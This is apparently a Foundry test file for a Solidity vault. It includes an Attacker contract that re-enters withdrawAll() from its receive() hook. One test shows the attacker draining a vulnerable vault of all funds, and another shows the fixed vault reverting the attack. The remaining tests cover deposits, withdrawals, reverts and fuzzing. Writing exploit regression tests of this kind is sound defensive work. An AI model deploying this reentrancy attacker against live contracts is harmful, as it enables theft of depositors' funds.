// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {Vault} from "../src/Vault.sol";
import {VulnerableVault} from "../src/VulnerableVault.sol";

interface IVault {
    function deposit() external payable;
    function withdrawAll() external;
}

/// @notice Malicious contract that re-enters withdrawAll() from its receive() hook.
contract Attacker {
    IVault public immutable vault;
    uint256 public reentries;

    constructor(address _vault) {
        vault = IVault(_vault);
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdrawAll();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether && reentries < 50) {
            reentries++;
            vault.withdrawAll();
        }
    }
}

contract VaultTest is Test {
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        vm.deal(alice, 10 ether);
        vm.deal(bob, 10 ether);
    }

    // ---------------------------------------------------------------
    // Exploit on the original contract
    // ---------------------------------------------------------------

    function test_Exploit_DrainsVulnerableVault() public {
        VulnerableVault vulnerable = new VulnerableVault();

        vm.prank(alice);
        vulnerable.deposit{value: 5 ether}();
        vm.prank(bob);
        vulnerable.deposit{value: 4 ether}();
        assertEq(address(vulnerable).balance, 9 ether);

        Attacker attacker = new Attacker(address(vulnerable));
        attacker.attack{value: 1 ether}();

        // The attacker deposited 1 ETH and walked away with all 10 ETH.
        assertEq(address(vulnerable).balance, 0);
        assertEq(address(attacker).balance, 10 ether);
    }

    // ---------------------------------------------------------------
    // Fixed contract
    // ---------------------------------------------------------------

    function test_Exploit_FailsOnFixedVault() public {
        Vault vault = new Vault();

        vm.prank(alice);
        vault.deposit{value: 5 ether}();
        vm.prank(bob);
        vault.deposit{value: 4 ether}();

        Attacker attacker = new Attacker(address(vault));
        // The re-entrant call reverts, so the whole attack reverts.
        vm.expectRevert(Vault.TransferFailed.selector);
        attacker.attack{value: 1 ether}();

        assertEq(address(vault).balance, 9 ether);
        assertEq(vault.balances(alice), 5 ether);
        assertEq(vault.balances(bob), 4 ether);
    }

    function test_DepositAndWithdraw() public {
        Vault vault = new Vault();

        vm.startPrank(alice);
        vault.deposit{value: 2 ether}();
        assertEq(vault.balances(alice), 2 ether);

        vault.withdrawAll();
        vm.stopPrank();

        assertEq(vault.balances(alice), 0);
        assertEq(alice.balance, 10 ether);
        assertEq(address(vault).balance, 0);
    }

    function test_RevertWhen_DepositZero() public {
        Vault vault = new Vault();
        vm.prank(alice);
        vm.expectRevert(Vault.ZeroAmount.selector);
        vault.deposit{value: 0}();
    }

    function test_RevertWhen_NothingToWithdraw() public {
        Vault vault = new Vault();
        vm.prank(alice);
        vm.expectRevert(Vault.NothingToWithdraw.selector);
        vault.withdrawAll();
    }

    function testFuzz_DepositWithdraw(uint96 amount) public {
        vm.assume(amount > 0);
        Vault vault = new Vault();
        vm.deal(alice, amount);

        vm.startPrank(alice);
        vault.deposit{value: amount}();
        vault.withdrawAll();
        vm.stopPrank();

        assertEq(alice.balance, amount);
        assertEq(address(vault).balance, 0);
    }
}
